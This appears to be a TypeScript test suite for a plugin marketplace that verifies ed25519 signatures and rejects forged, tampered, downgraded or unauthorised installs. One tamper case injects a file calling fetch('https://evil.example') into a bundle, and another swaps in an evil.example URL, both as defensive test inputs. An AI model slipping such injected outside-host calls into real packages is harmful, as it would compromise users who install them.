// Flowlets from the Marketplace (#1318, docs/specs/flowlets.md
// "Marketplace"): the server installs one only with the Marketplace's
// signature over exactly this address, version, these files and this
// publisher. Mostly refusals. The keys are made here, at runtime.
import { z } from "zod";
import { test } from "node:test";
import assert from "node:assert/strict";
import { createHash, generateKeyPairSync, sign, type KeyObject } from "node:crypto";
import { mkdtempSync, readFileSync, readdirSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import type { Identity } from "../modules/shared/types";

process.env.FLOWPLAN_DATA_DIR = mkdtempSync(join(tmpdir(), "flowplan-flowlet-market-"));
delete process.env.FLOWPLAN_MARKETPLACE_URL;
delete process.env.FLOWPLAN_MARKETPLACE_KEYS;
const { all, id, one, run } = await import("../modules/platform/db");
const { createWorkspace } = await import("../modules/workspaces/seed");
const { command } = await import("../modules/api/api");
const { readZip, writeZip } = await import("../modules/import-export/archive");
const { instanceSettings, saveInstanceSettings } = await import("../modules/instance/instance-settings");
const { readBundle } = await import("../modules/flowlets/flowlet-bundle");
const { readUpload } = await import("../modules/platform/storage");
const flowlets = await import("../modules/flowlets/flowlets");
const plugins = await import("../modules/marketplace/plugins");
const pkgs = await import("../modules/marketplace/marketplace-package");
const { checkPackage } = await import("../modules/marketplace/marketplace-check");
const sig = await import("../modules/flowlets/flowlet-signature");

async function person(name: string, isAdmin = false): Promise<Identity> {
  const uid = id();
  await run("INSERT INTO users(id,subject,name,email) VALUES(?,?,?,?)", uid, uid, name, `${name}@example.test`);
  return { id: uid, name, email: `${name}@example.test`, groups: [], isAdmin, disabled: 0, created_at: "" };
}
async function fails<T>(fn: () => T, status: number, message?: RegExp) {
  await assert.rejects(
    async () => fn(),
    (e: { status?: number; message?: string }) => {
      assert.equal(e.status, status, e.message);
      if (message) assert.match(e.message || "", message);
      return true;
    },
  );
}
const owner = await person("fm-owner", true),
  editor = await person("fm-editor"),
  creator = await person("fm-creator"),
  viewer = await person("fm-viewer"),
  guest = await person("fm-guest"),
  stranger = await person("fm-stranger");
async function workspace(name: string) {
  const wid = await createWorkspace(owner.id, name);
  for (const [who, role] of [[editor, "editor"], [creator, "editor"], [viewer, "viewer"], [guest, "editor"]] as const) await run("INSERT INTO members VALUES(?,?,?)", wid, who.id, role);
  await run("INSERT INTO workspace_guests(workspace_id,user_id) VALUES(?,?)", wid, guest.id);
  return wid;
}

// ---- Keys and packages ----
type Pair = { publicKey: KeyObject; privateKey: KeyObject };
const keyPair = (): Pair => generateKeyPairSync("ed25519");
const pub = (k: Pair) => k.publicKey.export({ type: "spki", format: "der" }).toString("base64");
const keyId = (k: Pair) => createHash("sha256").update(k.publicKey.export({ type: "spki", format: "der" })).digest("hex").slice(0, 16);
const trust = (...pairs: Pair[]) => (process.env.FLOWPLAN_MARKETPLACE_KEYS = pairs.map(pub).join(","));
const main = keyPair();

const dir = "examples/flowlet-tasks";
const example = JSON.parse(readFileSync(join(dir, "flowplan-plugin.json"), "utf8"));
example.grants.sort();
type Patch = z.core.$loose["in"];
const bundleZip = async (patch: Patch = {}, extra: Record<string, string> = {}) =>
  await writeZip(
    new Map<string, Buffer>([
      ...readdirSync(dir).map((name): [string, Buffer] => [name, name === "flowplan-plugin.json" ? Buffer.from(JSON.stringify({ ...example, ...patch })) : readFileSync(join(dir, name))]),
      ...Object.entries(extra).map(([name, text]): [string, Buffer] => [name, Buffer.from(text)]),
    ]),
  );
type PackageManifest = {
  author?: { name: string; handle: string };
  marketplace: { slug: string; version: number; url: string; flowlet?: { hash: string; key: string; signature: string | string[] } };
};
type Options = { slug?: string; version?: number; publisher?: string; zip?: Buffer; key?: Pair | null; message?: (parts: string[]) => string; change?: (manifest: PackageManifest) => void };
// A package as the Marketplace hands it out (flowplan-marketplace
// lib/flowlet-publish.ts), and what a test changes about it afterwards.
async function packageOf(o: Options = {}) {
  const slug = o.slug ?? "task-list",
    version = o.version ?? 1,
    publisher = o.publisher ?? "mara",
    key = o.key === undefined ? main : o.key;
  const zip = o.zip ?? (await bundleZip());
  const { hash } = await readBundle(zip);
  const parts = ["flowplan-flowlet/1", slug, String(version), hash, publisher];
  const manifest = {
    format: "flowplan-marketplace-1",
    kind: "flowlet",
    title: "Task list",
    titles: { en: "Task list" },
    summary: { en: "Tasks." },
    category: "other",
    tags: [],
    minVersion: "0.16.0",
    language: "en",
    payload: "payload/flowlet.zip",
    license: "MIT",
    author: { name: "Mara", handle: publisher },
    marketplace: {
      id: "x",
      slug,
      version,
      url: `https://marketplace.flowplan.org/t/${slug}`,
      ...(!!key && { flowlet: { hash, key: keyId(key), signature: sign(null, Buffer.from(o.message ? o.message(parts) : parts.join("\n")), key.privateKey).toString("base64") } }),
    },
  };
  o.change?.(manifest);
  return { bytes: await writeZip(new Map([["template.json", Buffer.from(JSON.stringify(manifest))], ["payload/flowlet.zip", zip]])), hash };
}
const install = async (who: Identity, workspaceId: string, o: Options = {}) => await pkgs.importPackage(who, await pkgs.readPackage((await packageOf(o)).bytes), { workspaceId });
const preview = async (who: Identity, o: Options = {}) => {
  const shown = await pkgs.packagePreviewFor(who, await pkgs.readPackage((await packageOf(o)).bytes));
  assert.ok("flowlet" in shown);
  return shown;
};
// The workspace's Flowlets as the settings list them.
const listed = async (wid: string) => (await plugins.listPlugins(owner, wid)).plugins.filter((p) => p.kind === "bundle");
const count = async (wid: string) => (await one<{ n: number }>("SELECT count(*) n FROM plugins WHERE workspace_id=?", wid))!.n;

// ---- Closed without a key ----
test("without a usable key nothing is installed", async () => {
  const wid = await workspace("No key");
  // Unset: the Marketplace's own key is built in, and only that one counts.
  for (const value of [undefined, ""]) {
    if (value === undefined) delete process.env.FLOWPLAN_MARKETPLACE_KEYS;
    else process.env.FLOWPLAN_MARKETPLACE_KEYS = value;
    assert.deepEqual([...sig.marketplaceKeys().keys()], ["0251be518a0997c7"]);
    await fails(() => install(owner, wid), 403, /den diese Instanz nicht kennt/);
  }
  for (const value of ["off", "not a key", pub(main).slice(4), generateKeyPairSync("x25519").publicKey.export({ type: "spki", format: "der" }).toString("base64"), main.privateKey.export({ type: "pkcs8", format: "der" }).toString("base64")]) {
    process.env.FLOWPLAN_MARKETPLACE_KEYS = value;
    assert.equal(sig.marketplaceKeys().size, 0);
    await fails(() => install(owner, wid), 403, /keinen Schlüssel/);
  }
  const p = await preview(owner);
  assert.match(p.flowlet.problem!, /keinen Schlüssel/);
  assert.deepEqual(p.flowlet.workspaces, {});
  assert.equal(await count(wid), 0);
  trust(main);
});

// ---- Installing ----
test("a signed Flowlet is installed, says who published it and still waits for its approval", async () => {
  const wid = await workspace("Install");
  const p = await preview(owner, { change: (m) => ((m.author!.name = "Flowplan Team"), (m.marketplace.url = "https://evil.example/t/x")) });
  assert.equal(p.author, "mara", "the signed handle, not the free name");
  assert.equal(p.url, "https://marketplace.flowplan.org/t/task-list", "the signed address, not the file's");
  assert.equal(p.flowlet.problem, null);
  assert.deepEqual(p.flowlet.workspaces[wid], { state: "new", installed: null, wider: [], may: true });
  assert.deepEqual(p.flowlet.grants.map((g) => g.grant), example.grants);

  const { hash } = await packageOf();
  const done = await install(owner, wid);
  assert.deepEqual({ kind: done.kind, updated: done.updated, active: done.active }, { kind: "flowlet", updated: false, active: true });
  const [view] = await listed(wid);
  assert.equal(view.id, done.flowletId);
  assert.equal(view.hash, hash);
  assert.equal(view.publisher, "mara");
  assert.deepEqual(view.marketplace, { slug: "task-list", version: 1, publisher: "mara" });
  assert.equal(view.consent.approved, null, "nobody approved its grants yet");
  const version = (await one<{ source: string; signature: string }>("SELECT source,signature FROM plugin_versions WHERE plugin_id=?", view.id))!;
  assert.equal(version.source, "marketplace");
  assert.equal(JSON.parse(version.signature).key, keyId(main));
  assert.equal((await readBundle((await readUpload(`flowlet-${hash}`))!)).hash, hash);
  assert.ok(await one("SELECT 1 FROM audit WHERE action='flowlet.install' AND resource_id=?", view.id));
  // The network stays under the administrators' list.
  const net = await install(owner, wid, { slug: "net", zip: await bundleZip({ grants: [...example.grants, "network:https://api.example.org"] }) });
  const netView = (await listed(wid)).find((x) => x.id === net.flowletId)!;
  assert.deepEqual(netView.consent.network, []);
  const netPreview = await preview(owner, { slug: "net2", zip: await bundleZip({ grants: ["network:https://api.example.org"], dataSources: {}, blocks: [{ type: "a", label: "A" }] }) });
  assert.deepEqual(netPreview.flowlet.grants, [{ grant: "network:https://api.example.org", blocked: true }]);
});

test("only what was signed is stored: nothing hidden in the ZIP around the files", async () => {
  const wid = await workspace("Clean");
  const zip = await bundleZip();
  const { hash } = await readBundle(zip);
  // The same files with bytes in front of the ZIP: the same hash, another file.
  const padded = Buffer.concat([zip.subarray(0, zip.length - 2), Buffer.from([5, 0]), Buffer.from("extra")]);
  assert.equal((await readBundle(padded)).hash, hash);
  await install(owner, wid, { zip: padded });
  assert.ok(!(await readUpload(`flowlet-${hash}`))!.includes("extra"));
});

// ---- Refusals: the signature ----
test("refused: unsigned, unknown key, forged, swapped, changed", async () => {
  const wid = await workspace("Forged");
  const other = keyPair();
  await fails(() => install(owner, wid, { key: null }), 403, /nicht vom Marketplace signiert/);
  await fails(() => install(owner, wid, { key: other }), 403, /Schlüssel signiert, den diese Instanz nicht kennt/);
  const invalid = {
    "another key's signature under the known key's id": { key: other, change: (m) => (m.marketplace.flowlet!.key = keyId(main)) },
    "swapped slug": { change: (m) => (m.marketplace.slug = "calendar") },
    "raised version": { change: (m) => (m.marketplace.version = 99) },
    "version as text": { change: (m) => (m.marketplace.version = 1.5) },
    "swapped publisher": { change: (m) => (m.author!.handle = "flowplan") },
    "no publisher": { change: (m) => delete m.author },
    "line break in the slug": { change: (m) => (m.marketplace.slug = "task-list\n1") },
    "another hash named": { change: (m) => (m.marketplace.flowlet!.hash = "0".repeat(64)) },
    "no signature text": { change: (m) => (m.marketplace.flowlet!.signature = "") },
    "a list as signature": { change: (m) => (m.marketplace.flowlet!.signature = ["x"]) },
    "a signature for another purpose": { message: (parts) => ["flowplan-theme/1", ...parts.slice(1)].join("\n") },
    "without the first line": { message: (parts) => parts.slice(1).join("\n") },
    "the four lines of the first draft": { message: (parts) => parts.slice(0, 4).join("\n") },
  } satisfies Record<string, Options>;
  for (const [name, options] of Object.entries(invalid)) {
    await fails(() => install(owner, wid, options), 403, /passt nicht/).catch((e) => {
      throw new Error(`${name}: ${e.message}`);
    });
    assert.ok((await preview(owner, options)).flowlet.problem, name);
  }
  assert.equal(await count(wid), 0);
});

test("refused: files or a manifest changed after signing, also with the hash adjusted", async () => {
  const wid = await workspace("Changed");
  const good = await pkgs.readPackage((await packageOf()).bytes);
  assert.ok(good.payload.kind === "flowlet");
  const { bundle } = good.payload;
  const signed = z.looseObject({ flowlet: z.looseObject({}) });
  for (const zip of [await bundleZip({}, { "extra.js": "fetch('https://evil.example')" }), await bundleZip({ grants: [...example.grants, "user.self"] }), await bundleZip({ name: "Other name" })]) {
    const changed = await readBundle(zip);
    for (const hash of [undefined, changed.hash]) {
      const marketplace = signed.parse(structuredClone(good.manifest.marketplace));
      if (hash) marketplace.flowlet.hash = hash;
      await fails(() => pkgs.importPackage(owner, { ...good, manifest: { ...good.manifest, marketplace }, payload: { kind: "flowlet", zip, bundle: changed } }, { workspaceId: wid }), 403, /passt nicht/);
    }
    // The parsed bundle handed along is not believed either.
    await fails(() => pkgs.importPackage(owner, { ...good, payload: { kind: "flowlet", zip, bundle } }, { workspaceId: wid }), 403, /passt nicht/);
  }
  assert.equal(await count(wid), 0);
});

test("key rotation: both keys while it lasts, then only the new one", async () => {
  const wid = await workspace("Rotation");
  const next = keyPair();
  trust(main, next);
  await install(owner, wid, { slug: "a" });
  await install(owner, wid, { slug: "b", key: next });
  trust(next);
  await fails(() => install(owner, wid, { slug: "c" }), 403, /nicht kennt/);
  await install(owner, wid, { slug: "c", key: next });
  // What is installed stays.
  assert.equal((await listed(wid)).filter((p) => p.publisher === "mara").length, 3);
  trust(main);
});

// ---- Updates ----
test("an update adds a version, never loads by itself, and asks again for wider grants", async () => {
  const wid = await workspace("Updates");
  const { hash: h1 } = await packageOf();
  const first = await install(owner, wid);
  await command(owner, { action: "flowlet.approve", pluginId: first.flowletId, hash: h1, workspaceId: wid });
  const zip2 = await bundleZip({ version: "2.0.0", grants: [...example.grants, "network:https://api.example.org"] });
  const p = await preview(owner, { version: 2, zip: zip2 });
  assert.deepEqual(p.flowlet.workspaces[wid], { state: "update", installed: example.version, wider: ["network:https://api.example.org"], may: true });
  const second = await install(owner, wid, { version: 2, zip: zip2 });
  assert.deepEqual({ id: second.flowletId, updated: second.updated, active: second.active }, { id: first.flowletId, updated: true, active: false });
  let [view] = await listed(wid);
  assert.equal(view.hash, h1, "still the old version");
  assert.equal(view.marketplace?.version, 2);
  const { hash: h2 } = await packageOf({ zip: zip2 });
  await command(owner, { action: "flowlet.activate", pluginId: first.flowletId, hash: h2 });
  [view] = await listed(wid);
  assert.equal(view.consent.approved, null);
  assert.deepEqual(view.consent.wider, ["network:https://api.example.org"]);

  // Never back: the older signed version, also after the newer one was deleted here.
  await fails(() => install(owner, wid), 409, /neuere Version/);
  await fails(() => install(owner, wid, { version: 2, zip: zip2 }), 409, /schon installiert/);
  await command(owner, { action: "flowlet.activate", pluginId: first.flowletId, hash: h1 });
  await command(owner, { action: "flowlet.version.delete", pluginId: first.flowletId, hash: h2 });
  await fails(async () => install(owner, wid, { version: 1, zip: await bundleZip({ version: "1.5.0" }) }), 409, /neuere Version/);
  assert.equal((await preview(owner)).flowlet.workspaces[wid].state, "older");

  // The same address from somebody else (an account's handle taken over).
  await fails(() => install(owner, wid, { version: 3, publisher: "eve" }), 409, /jemand anderem/);
  // Published anew with the same files: nothing new to load.
  const same = await install(owner, wid, { version: 3 });
  assert.equal(same.active, true);
  assert.equal((await flowlets.flowletVersions(owner, first.flowletId!)).versions.length, 1);
});

test("a version uploaded by hand onto a marketplace Flowlet carries no publisher", async () => {
  const wid = await workspace("By hand");
  const first = await install(owner, wid);
  const own = await flowlets.uploadFlowlet(owner, { workspaceId: wid, flowletId: first.flowletId, zip: await bundleZip({ version: "9.0.0" }) });
  await command(owner, { action: "flowlet.activate", pluginId: first.flowletId, hash: own.hash });
  const [view] = await listed(wid);
  assert.equal(view.publisher, null);
  const { versions } = await flowlets.flowletVersions(owner, first.flowletId!);
  assert.deepEqual(versions.map((v) => v.marketplace?.publisher ?? null).sort(), ["mara", null]);
});

// ---- Who, and where ----
test("refused: who may not create Flowlets, and where they are switched off", async () => {
  const wid = await workspace("Rights");
  for (const who of [viewer, editor, stranger]) await assert.rejects(() => install(who, wid), (e: { status?: number }) => e.status === 403 || e.status === 404);
  await fails(() => install(guest, wid), 403);
  await fails(() => install({ ...owner, demo: true }, wid), 403);
  await fails(() => install({ ...owner, apiScope: "read" }, wid), 403);
  assert.equal((await preview(editor)).flowlet.workspaces[wid].may, false);
  assert.equal((await preview(viewer)).flowlet.workspaces[wid], undefined);

  // With the group permission: install, but no update of someone else's.
  const group = id();
  await run("INSERT INTO groups(id,workspace_id,name) VALUES(?,?,?)", group, wid, "Builders");
  await run("INSERT INTO group_members(group_id,user_id) VALUES(?,?)", group, creator.id);
  await flowlets.setGroupRights(owner, { groupId: group, rights: [flowlets.FLOWLET_RIGHT] });
  await install(creator, wid, { slug: "mine" });
  await install(owner, wid);
  await fails(async () => install(creator, wid, { version: 2, zip: await bundleZip({ version: "2.0.0" }) }), 403);
  assert.equal((await preview(creator, { version: 2 })).flowlet.workspaces[wid].may, false);

  process.env.FLOWLETS = "off";
  await fails(() => install(owner, wid, { slug: "off" }), 403, /ausgeschaltet/);
  assert.match((await preview(owner)).flowlet.problem!, /ausgeschaltet/);
  delete process.env.FLOWLETS;
  await saveInstanceSettings({ modulesOff: ["marketplace"] });
  await assert.rejects(() => install(owner, wid, { slug: "off" }));
  await saveInstanceSettings({ modulesOff: [] });
  assert.equal(await count(wid), 2);
});

test("limits: 50 Flowlets a workspace, 50 versions each", async () => {
  const wid = await workspace("Limits");
  const first = await install(owner, wid);
  for (let i = 0; i < 49; i++) await run("INSERT INTO plugin_versions(plugin_id,hash,manifest,created_at) VALUES(?,?,'{}',0)", first.flowletId!, String(i).padStart(64, "0"));
  await fails(async () => install(owner, wid, { version: 2, zip: await bundleZip({ version: "2.0.0" }) }), 409, /50 Versionen/);
  for (let i = 0; i < 49; i++) await run("INSERT INTO plugins(id,workspace_id,url,origin,manifest,permissions,settings,enabled,public,created_at,updated_at) VALUES(?,?,?,'','{}','[]','{}',1,0,0,0)", id(), wid, `https://x.example/${i}`);
  await fails(() => install(owner, wid, { slug: "one-more" }), 409, /50 Block-Erweiterungen/);
});

test("a blocked package is blocked everywhere, for updates and after removing it", async () => {
  const a = await workspace("Block A"),
    b = await workspace("Block B"),
    c = await workspace("Block C");
  const slug = "blocked-one";
  const inA = await install(owner, a, { slug });
  const inB = await install(owner, b, { slug });
  const before = await instanceSettings();
  await flowlets.blockFlowlet(owner, { pluginId: inA.flowletId, blocked: true });
  assert.deepEqual(await instanceSettings(), before, "the other settings read as before");
  const blocked = async (pluginId: string) => (await one<{ blocked: number }>("SELECT blocked FROM plugins WHERE id=?", pluginId))?.blocked;
  assert.equal(await blocked(inB.flowletId!), 1);
  await fails(() => install(owner, c, { slug }), 403, /gesperrt/);
  await fails(async () => install(owner, b, { slug, version: 2, zip: await bundleZip({ version: "2.0.0" }) }), 403, /gesperrt/);
  await plugins.deletePlugin(owner, { pluginId: inB.flowletId });
  await fails(() => install(owner, b, { slug }), 403, /gesperrt/);
  assert.equal((await preview(owner, { slug })).flowlet.workspaces[c].state, "blocked");
  await flowlets.blockFlowlet(owner, { pluginId: inA.flowletId, blocked: false });
  await install(owner, b, { slug });
  assert.equal((await flowlets.adminFlowlets()).find((f) => f.id === inA.flowletId)?.publisher, "mara");
});

// ---- Publishing and the review's check ----
test("publish: whoever manages it, the plain bundle, never someone else's from the Marketplace", async () => {
  const wid = await workspace("Publish");
  const own = await flowlets.uploadFlowlet(owner, { workspaceId: wid, zip: await bundleZip() });
  const source = { kind: "flowlet" as const, workspaceId: wid, id: own.id };
  for (const who of [editor, viewer, guest]) await fails(() => pkgs.packageDraft(who, source), 403);
  await assert.rejects(() => pkgs.packageDraft(stranger, source));
  const elsewhere = await workspace("Elsewhere");
  await fails(() => pkgs.packageDraft(owner, { ...source, workspaceId: elsewhere }), 404);
  const draft = await pkgs.packageDraft(owner, source);
  assert.deepEqual({ kind: draft.kind, title: draft.title, minVersion: draft.minVersion, notes: draft.notes }, { kind: "flowlet", title: example.name, minVersion: "0.16.0", notes: [{ code: "flowlet-source", count: readdirSync(dir).length }] });
  const built = await pkgs.buildPackage(owner, source, { titles: { de: "", en: "Task list" }, summary: { de: "", en: "Tasks." } });
  const entries = await readZip(built.bytes, { foreign: true });
  assert.deepEqual([...entries.keys()].sort(), ["payload/flowlet.zip", "template.json"]);
  assert.equal((await readBundle(entries.get("payload/flowlet.zip")!)).hash, own.hash);
  assert.equal(JSON.parse(entries.get("template.json")!.toString()).marketplace, undefined);
  // An own package is not signed: not even its author can install it from the file.
  const pkg = await pkgs.readPackage(built.bytes);
  await fails(() => pkgs.importPackage(owner, pkg, { workspaceId: elsewhere }), 403, /nicht vom Marketplace signiert/);
  const foreign = await install(owner, wid);
  await fails(() => pkgs.packageDraft(owner, { ...source, id: foreign.flowletId }), 409, /selbst aus dem Marketplace/);
});

test("the import check: an unsigned submission passes with a warning and installs nothing", async () => {
  const wid = await workspace("Check");
  const unsigned = await checkPackage(owner, (await packageOf({ key: null })).bytes, { workspaceId: wid });
  assert.equal(unsigned.ok, true, JSON.stringify(unsigned.errors));
  assert.deepEqual(unsigned.creates, { flowlets: 1, files: readdirSync(dir).length, grants: example.grants });
  assert.deepEqual(unsigned.warnings.map((w) => w.code), ["flowlet_signature_unsigned"]);
  assert.deepEqual({ ran: unsigned.dryRun.ran, rolledBack: unsigned.dryRun.rolledBack }, { ran: true, rolledBack: false });
  assert.deepEqual((await checkPackage(owner, (await packageOf()).bytes, { workspaceId: wid })).warnings, []);
  const broken = await writeZip(new Map([["index.html", Buffer.from("<p>")]]));
  const pkg = await readZip((await packageOf()).bytes, { foreign: true });
  pkg.set("payload/flowlet.zip", broken);
  const bad = await checkPackage(owner, await writeZip(pkg), { workspaceId: wid });
  assert.deepEqual({ ok: bad.ok, code: bad.errors[0]?.code }, { ok: false, code: "package_flowlet" });
  assert.equal(await count(wid), 0);
  assert.equal((await all("SELECT 1 FROM plugins WHERE workspace_id=?", wid)).length, 0);
});
